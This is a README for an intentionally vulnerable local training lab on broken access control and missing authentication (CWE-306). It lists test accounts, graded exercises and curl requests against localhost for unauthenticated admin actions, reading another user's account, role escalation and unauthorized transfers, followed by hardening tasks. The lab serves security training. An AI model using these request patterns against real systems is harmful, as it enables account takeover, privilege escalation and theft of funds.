# BAC + CWE-306 Home Lab (Beginner -> Intermediate)

## Scope
This lab intentionally includes broken access control and missing-auth vulnerabilities for legal training in your own environment.

## Run
```bash
cd /lab
docker compose up --build
```

If running from host:
```bash
cd bac-cwe306-lab
docker compose up --build
```

Base URL: `http://localhost:3000`

## Test Accounts
- `alice / alice123` (user)
- `bob / bob123` (user)
- `charlie / charlie123` (support)
- `admin / admin123` (admin)

## Learning Path

### Level 1 (Beginner): Find Missing Authentication (CWE-306)
1. Call `POST /api/admin/maintenance/reindex` **without token**.
2. Observe success response for an admin-only operation.
3. Report as `CWE-306`.

Extra:
1. Call `POST /api/keys/reset` without token.
2. Rotate another user's API key.

### Level 2 (Beginner+): Basic BOLA / IDOR
1. Login as Alice via `POST /api/auth/login`.
2. Use Alice token on `GET /api/accounts/u2`.
3. You can read Bob's account balance (ownership check missing).

### Level 3 (Intermediate): Privilege Escalation via BAC
1. Login as Alice (role user).
2. Call `POST /api/admin/users/u1/role` with `{"role":"admin"}`.
3. Re-login as Alice and verify token now has admin role.

### Level 4 (Intermediate): Business Logic + BAC Abuse
1. Login as Alice.
2. Transfer money from Bob to Alice via `POST /api/transfers` using:
   - `fromUserId: "u2"`
   - `toUserId: "u1"`
3. Observe unauthorized debit succeeds.

## Useful cURL snippets

Login:
```bash
curl -s -X POST http://localhost:3000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"alice123"}'
```

Unauthenticated critical action (CWE-306):
```bash
curl -s -X POST http://localhost:3000/api/admin/maintenance/reindex \
  -H 'Content-Type: application/json' \
  -d '{"requestedBy":"attacker"}'
```

BOLA read (replace TOKEN):
```bash
curl -s http://localhost:3000/api/accounts/u2 \
  -H "Authorization: Bearer TOKEN"
```

Role escalation:
```bash
curl -s -X POST http://localhost:3000/api/admin/users/u1/role \
  -H "Authorization: Bearer TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"role":"admin"}'
```

Unauthorized transfer:
```bash
curl -s -X POST http://localhost:3000/api/transfers \
  -H "Authorization: Bearer TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"fromUserId":"u2","toUserId":"u1","amount":500}'
```

## Suggested Real-World Workflow
1. Recon endpoints (`/api/public/status`, auth flow, admin routes).
2. Build low-privileged session.
3. Enumerate object IDs (`u1`, `u2`, etc.).
4. Test horizontal and vertical access controls.
5. Validate impact (read, modify, critical action execution).
6. Write report with: endpoint, expected vs actual, CWE mapping, business impact, fix.

## Hardening Tasks (Blue-Team Practice)
After exploitation practice, patch the app by:
1. Adding `authRequired` + role checks to admin routes.
2. Adding ownership checks (`req.user.sub === req.params.userId`) unless admin/support.
3. Restricting transfer source account to `req.user.sub` unless privileged role.
4. Adding audit logs for denied/critical actions.
5. Returning generic errors to reduce sensitive info leaks.

